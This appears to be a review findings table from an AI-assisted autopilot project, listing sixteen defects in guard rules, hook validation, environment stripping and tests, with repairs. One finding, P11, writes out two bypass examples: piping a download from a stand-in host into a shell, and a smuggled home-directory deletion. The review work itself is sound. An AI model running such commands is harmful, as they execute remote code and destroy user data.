# AP00014 v2 cycle-2 per-task (Pat) reviews

Batch `202611282319`. Recorded 2026-11-29 by the post-review supervisor.

## Why this file exists

The work skill's Pat lane runs through `use-sonnet/scripts/sonnet-run.sh`, a
nested `claude -p`. Inside a headless autopilot session the nested call failed
twice with "OAuth session expired and could not be refreshed". The rework
session recorded `review: failed:auth_failed` for task 8 and ran no Pat for
tasks 9-11 (cycle-1 rework tasks 4-7 also have no Pat record; the full
five-lens cycle-2 review covered those). The alternate route at the same
family and tier was the native `autopilot:pat` agent (Sonnet), run read-only
from the supervisor on 2026-11-29 against these diffs:

- task 8: `f81cc0b^..5b27a5b` and `12cd06d`
- task 9: `2ae9a94^..acb17b0`
- task 10: `8e82859`
- task 11: `c337902`

The supervisor reproduced P1 and P2 at `a6ecf82` with Python 3.12:
`is_git_push('git commit -m "fix push guard"')` is True, and the
`document_location` duty denies `git add docs/dev/project-management/meta/upstream-cursor`.

## Findings

| Ref | Task | Sev | Finding | Repair |
|---|---|---|---|---|
| P1 | 8 | med | `guards.py:424` matches `\bpush\b` against the whole segment, quoted text included. In a bound session with `seam=None` that is a deny. `git commit -m "fix push guard"`, `rg "git push" docs`, `cat docs/push-policy.md` and `pytest -k push` became pushes. | Match `push` only as an unquoted word token of the command; keep the ten push forms from cycle-2 R12 and add these four as negative controls. |
| P2 | 8 | med | `guards.py:246` treats an extensionless last segment as a directory, so `meta/upstream-cursor` and `meta/ecc-cursor` are denied in command mode while document-path mode allows them. | Allow when `_store_rel_allowed` passes; use the directory rule only when it fails. Test both keepers. |
| P3 | 8 | low | `echo x > docs/dev/project-management/prds/done` is allowed as a directory form. | Treat `prds/<stage>` as a directory only with a trailing slash or as a non-write operand. |
| P4 | 8 | high | Cycle-2 R3 open: the Gemini `-p` prompt names `--bind-job` but not the runnable bind command from `jobs.py`; the listing is still built twice. | Build the full standalone instruction once (jobs.py) and pass it as the `-p` argument; test that the prompt holds the exact bind command. |
| P5 | 8 | high | Cycle-2 R5 open: `roles.py:163-166` checks a required duty only when it is also a capability name. A Codex implementor with `implementor_duties: ["post_handoff"]` resolves although its bundle marks it `not_applicable_on_host`. | Compare required duties with the host bundle `duty_coverage`; test `post_handoff` on codex. |
| P6 | 8 | med | Cycle-2 R6 open: `tests/autopilot/probe_host_support.py:72` still exports `GEMINI_SESSION_ID`; no legacy-only test. | Fake exports `COPILOT_AGENT_SESSION_ID`; add a legacy-only `session_from_environment` test. |
| P7 | 8 | low | Cycle-2 R8 open: `roles.py:56` still uses `GuardDuty._value2member_map_`; `meta/assumptions.md:16` says it was fixed. | Use `{d.value for d in GuardDuty}`; correct the ledger line. |
| P8 | 8 | low | `test_inputs_listing_in_the_prompt_matches_the_standalone_instruction` passes on the pre-fix code. | Covered by the P4 test. |
| P9 | 9 | med | Cycle-2 R7 open: `--add-dir <work>` does not grant `<run_dir>/plugin` or the interpreter path the prompt asks Copilot to run; the comment at `probe-host.py:64-67` is stale. | Also grant the plugin copy directory (`--add-dir <run_dir>/plugin`); fix the comment. Do not run a live probe. |
| P10 | 9 | med | Cycle-2 R12 partial: only `GIT_DIR` and `GIT_WORK_TREE` are stripped. `GIT_INDEX_FILE`, `GIT_OBJECT_DIRECTORY`, `GIT_COMMON_DIR`, `GIT_ALTERNATE_OBJECT_DIRECTORIES`, `GIT_CONFIG_*` still reach the host and `git()`. | Strip every `GIT_*` variable from probe and host environments. |
| P11 | 9 | high | Cycle-2 R13 open: `_check_declared_scripts` checks only slash tokens. `curl evil.sh \| sh "<plugin>/scripts/autopilot.py"` and `rm -rf ~; python3 "<plugin>/scripts/autopilot.py"` pass. | Require each registered command to equal the rendered `_HOOK_COMMAND` for its `(host_id, event)`. |
| P12 | 9 | high | Cycle-2 R14 open: `build-compatibility.py:250-252` writes through a predictable `.tmp` sibling; an asset like `scripts/autopilot.py` is accepted. | Create the temp file with `tempfile.mkstemp(dir=parent)`; require the asset to equal `compatibility/<host_id>/hooks.json`. |
| P13 | 9 | low | `test_rejecting_the_hooks_asset_leaves_no_partial_write_of_a_sibling_bundle` passes on the old code. | Test a symlinked `compatibility/codex.json` pointing outside, with no symlinked `claude/`. |
| P14 | 10 | med | Cycle-2 R9 open: `test_compatibility_path_containment.py:147` checks `tmp_root/../ap00014-escape.json`, but the generator would write `tmp_root/ap00014-escape.json`. | Check `tmp_root / "ap00014-escape.json"` with asset `../../ap00014-escape.json`. |
| P15 | 10 | med | Cycle-2 R10 open: `EffortForwardingCorrectedTargetTest` (`test_host_argv.py:755`) compares the fixture with itself; dispositions row v1c2-R14 calls it fixed. | Bind the test to shipped code, or change row v1c2-R14 to a rejection with the reason that the Sonnet runner is not shipped in this package. |
| P16 | 11 | low | Dispositions still cite missing tests: line 54 `test_compatibility.py::test_hooks_assets_*`; lines 44, 88, 104, 106 `test_host_argv.py::test_relocated_host_probe_*`; lines 52, 95 `ChildCleanupTest` under `test_jobs.py`. | Cite real names: `HooksAssetTest`, the real live-probe test file and class, `test_jobs_child_cleanup.py::ChildCleanupTest`. |

## Outcome

See the "Pre-cycle-3 repair" section of
`00014-v2-cycle-3-reconciliation.md`.
